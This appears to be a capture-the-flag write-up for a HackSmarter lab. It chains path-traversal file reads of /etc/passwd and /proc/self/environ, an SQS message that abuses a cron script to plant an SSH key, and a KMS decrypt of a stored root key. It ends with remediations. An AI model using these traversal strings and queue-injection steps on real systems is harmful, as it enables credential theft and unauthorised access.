+++
date = '2026-12-12T10:19:07+03:00'
draft = false
title = 'Queued — HackSmarter'
tags = ["HackSmarter", "Linux", "Medium", "AWS", "Cloud", "S3", "SQS", "KMS", "LFI", "Path Traversal", "Cron", "SSH", "IAM", "Privilege Escalation", "CTF Writeup"]
feature = 'feature.png'
showTableOfContents = true
+++

## Overview

Queued is a medium HackSmarter lab built around a small software development company that hired me to test their web and cloud security posture. The objective was to obtain an initial foothold and escalate privileges inside the EC2 instance running their application, then retrieve the two flags planted on the instance to demonstrate impact.

The chain started with a local file inclusion in a homegrown CMS, which I used to read system files and eventually the process environment of the web user. That leaked a set of AWS credentials, and combined with a cron job that consumed messages from an SQS queue, it allowed me to write an SSH key anywhere the `gregor` user could write. Once on the box as `gregor`, a second set of AWS credentials led to an S3 backup bucket containing a KMS-encrypted SSH private key, which decrypted cleanly into root access.

## Step 1: Reconnaissance and Enumeration

I started with a service and default script scan against the target.

```
nmap -sV -sC -p- <target-ip>
```

```
PORT     STATE SERVICE REASON         VERSION
22/tcp   open  ssh     syn-ack ttl 46 OpenSSH 9.6p1 Ubuntu 3ubuntu13.20 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 2f:5e:42:b1:1d:60:96:f9:cb:e7:93:34:30:e3:8f:c5 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBFf6AZ80Ru/6pRVLGi3nDiwsE4ZAHAvGSP5r5llURAK/F4vc9GUGGiAzL4Ynxzf8HMU/NOLSyoPkzaPlorVWhOU=
|   256 7e:12:f2:dc:19:dc:2d:2e:5e:38:7c:7a:c4:fb:55:6d (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIM94pnXpCJeNeK7UnQQN2w9UkpnRuTJdtzqTs9rmJ0cU
8080/tcp open  http    syn-ack ttl 46 Werkzeug httpd 3.0.1 (Python 3.12.3)
| http-methods: 
|_  Supported Methods: OPTIONS GET HEAD
|_http-title: Nyan CMS \xE2\x99\xA1 Home
|_http-server-header: Werkzeug/3.0.1 Python/3.12.3
```

**Key Findings:**

- SSH (22) is exposed and running OpenSSH 9.6 on Ubuntu.
- Port 8080 hosts a Python/Werkzeug application called Nyan CMS.
- Nothing else is exposed, so the web application is the only realistic entry point.

### Port 8080 — Nyan CMS

The site is a small, retro-styled content management system. Its homepage introduces the product directly:

> Welcome to Nyan CMS! A tiny and adorable content management system made for people who love retro websites, pastel colors, and the nostalgic feeling of the old internet.

![](nyan-cms-home.png)

The application ships with a built-in editor and a sample `test.html` file.

![](cms-editor.png)

Clicking the file opened it in the editor, and I noticed the URL referenced the file directly through a `file` parameter.

![](cms-file-parameter.png)

To confirm how the editor handled arbitrary content, I created my own page named `hello.html`:

```
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <title>My First Page</title>
</head>
<body>
  <h1>Hello, world!</h1>
  <p>This is a simple web page.</p>
</body>
</html>
```

The editor simply rendered the file contents back to me, with no sign of server-side execution, so this was not a direct code execution path.

![](cms-editor-hello-html.png)

### Local File Inclusion

Since the `file` parameter was passed straight into a file read, I tested it for path traversal and successfully retrieved `/etc/passwd`.

![](lfi-etc-passwd.png)

That gave me the local account structure. Two interactive users stood out, alongside `sshd`, which told me SSH was the intended remote access path.

```
ubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash
gregor:x:1001:1001::/home/gregor:/bin/bash
```

![](lfi-system-users.png)

I then read `/etc/crontab`.

![](lfi-crontab.png)

A scheduled job was running as `gregor`, which made it an obvious escalation target. I recovered the script itself through the same LFI.

![](lfi-cron-script.png)

```
#!/bin/bash
# Expected message body: filename=report.txt, content=malicious activity

report=$(aws sqs receive-message \
    --queue-url 'https://sqs.us-east-1.amazonaws.com/402079573974/reports' \
    --region 'us-east-1' \
    --query 'Messages[0].Body' \
    --output text)

if [[ -n "$report" && "$report" != "None" ]]; then
    filename=$(echo "$report" | cut -d ',' -f 1 | cut -d '=' -f 2)
    content=$(echo "$report" | cut -d ',' -f 2- | cut -d '=' -f 2-)

    echo "$content" > "/home/gregor/reports/$filename"
fi
```

The script pulls a message from an SQS queue, splits the body into a `filename` and a `content` field, and writes the content to `/home/gregor/reports/$filename`. Because the filename is taken straight from the message with no sanitisation or path restriction, this is a classic arbitrary file write running as `gregor`.

## Step 2: Harvesting AWS Credentials via LFI

My first instinct was to go after the users' SSH keys through the LFI. Requesting their private keys returned an internal server error, so that route was closed.

![](lfi-private-key-error.png)

Instead, I enumerated the running process environment through `/proc`.

```
../../../../proc/self/environ
```

Since the application runs on AWS, this exposed the environment of the web user, including a set of AWS credentials.

![](lfi-proc-environ.png)

I configured a local profile with them.

```
aws configure --profile hsm-queued
```

```
AWS Access Key ID [None]: <REDACTED>
AWS Secret Access Key [None]: <REDACTED>
Default region name [None]: us-east-1
Default output format [None]: json
```

I verified the identity the key belonged to.

```
aws sts get-caller-identity --profile hsm-queued
```

![](aws-caller-identity.png)

The credentials were valid and had permission to interact with the `reports` SQS queue.

## Step 3: Initial Access as gregor

With queue access, I could feed the cron job a message of my own. The plan was to abuse the traversal in `filename` to drop my public key into `gregor`'s `authorized_keys` instead of the reports directory.

```
aws sqs send-message \
  --queue-url https://queue.amazonaws.com/402079573974/reports \
  --message-body "filename=../.ssh/authorized_keys, content='<my-public-key>'" \
  --profile hsm-queued
```

![](sqs-send-message.png)

I then checked the queue attributes to see whether the message was still waiting for the consumer to pick it up.

```
aws sqs get-queue-attributes \
  --queue-url https://queue.amazonaws.com/402079573974/reports \
  --attribute-names ApproximateNumberOfMessages \
  --profile hsm-queued
```

![](sqs-queue-attributes.png)

The literal key value caused problems with the message body, so I re-sent the message with the key read from a variable instead.

```
aws sqs send-message \
  --queue-url https://queue.amazonaws.com/402079573974/reports \
  --message-body "filename=../.ssh/authorized_keys, content=$(cat ~/.ssh/id_ed25519.pub)" \
  --profile hsm-queued
```

![](sqs-send-message-pubkey.png)

Checking the queue again confirmed the message was pending processing.

![](sqs-queue-pending.png)

The lab stopped before the message was consumed, so the first SSH attempt failed.

![](ssh-permission-denied.png)

After restarting the lab I resent the message, waited for the cron job to run, and logged in as `gregor`.

![](ssh-gregor.png)

## Step 4: Enumerating the Instance

Once on the box, the home directory immediately drew my attention: a `.aws` directory was sitting in `gregor`'s home.

![](gregor-home-dir.png)

Inside it were another set of AWS credentials.

![](gregor-aws-credentials.png)

I used them to look for S3 buckets.

```
aws s3 ls
```

A single backup bucket was visible.

![](s3-list-buckets.png)

Listing its contents revealed an encrypted archive.

```
aws s3 ls s3://backups-ef270a3b
```

![](s3-bucket-contents.png)

I downloaded it locally.

```
aws s3 cp s3://backups-ef270a3b/access.enc access.enc
```

![](s3-download-access-enc.png)

The file contained a ciphertext blob and the identifier of the KMS key used to encrypt it.

![](access-enc-contents.png)

KMS is AWS's managed key service: the blob can only be decrypted by a principal with `kms:Decrypt` permission on that specific key, which means possession of the file alone is not enough.

![](kms-key-overview.png)

First I confirmed which identity these credentials belonged to.

```
aws sts get-caller-identity
```

![](gregor-caller-identity.png)

## Step 5: Privilege Escalation via KMS

Using the AWS documentation for the `Decrypt` API, I decrypted the blob and base64-decoded the plaintext into a file.

```
aws kms decrypt \
    --ciphertext-blob fileb://encoded \
    --key-id 4d20329f-0f6f-4f4e-9d9d-78f58831a407 \
    --output text \
    --query Plaintext | base64 --decode > ExamplePlaintextFile
```

![](kms-decrypt-output.png)

The decrypted output was an SSH private key. I moved it into place and locked down the permissions.

```
cp ExamplePlaintextFile id_rsa
chmod 600 id_rsa
```

![](id-rsa-permissions.png)

The key authenticated me as `root`, completing the objective and giving me both planted flags.

![](root-shell.png)

## Resources

- [AWS KMS — Decrypt example](https://docs.aws.amazon.com/kms/latest/developerguide/example_kms_Decrypt_section.html)

## Conclusion

Queued chains a web vulnerability into a cloud misconfiguration loop that ends at root:

1. The Nyan CMS `file` parameter was vulnerable to path traversal, giving local file inclusion.
2. Reading `/etc/passwd` and `/etc/crontab` exposed a cron job running as `gregor` that consumed AWS SQS messages.
3. `/proc/self/environ` leaked AWS credentials for the web user, which had permission to publish to the `reports` queue.
4. The cron script used an unsanitised `filename` from the message body, so a crafted message wrote my SSH public key into `gregor`'s `authorized_keys` and gave me a shell as `gregor`.
5. AWS credentials stored in `gregor`'s `.aws` directory exposed an S3 backup bucket containing `access.enc`.
6. A KMS decrypt on the blob returned an SSH private key that logged me in as root.

To secure the environment, the following remediations are recommended:

- **Fix the file inclusion:** canonicalise the `file` parameter, resolve it against a fixed base directory, and allowlist the files the editor may open.
- **Harden the queue consumer:** derive the output filename with `basename`, validate it against an allowlist, and reject path separators instead of interpolating raw message content.
- **Keep secrets out of the environment:** load application secrets from a secrets manager or an instance role, never from environment variables readable through `/proc`.
- **Apply least privilege to IAM identities:** the web user should not be able to publish to the reporting queue, and `gregor` should not hold bucket and KMS decrypt permissions beyond what the job needs.
- **Protect backups:** never store SSH private keys in S3, even encrypted, and restrict `kms:Decrypt` on the key to the specific principals that require it.
- **Harden SSH:** disable direct root logins and enforce per-user keys or short-lived SSH certificates.
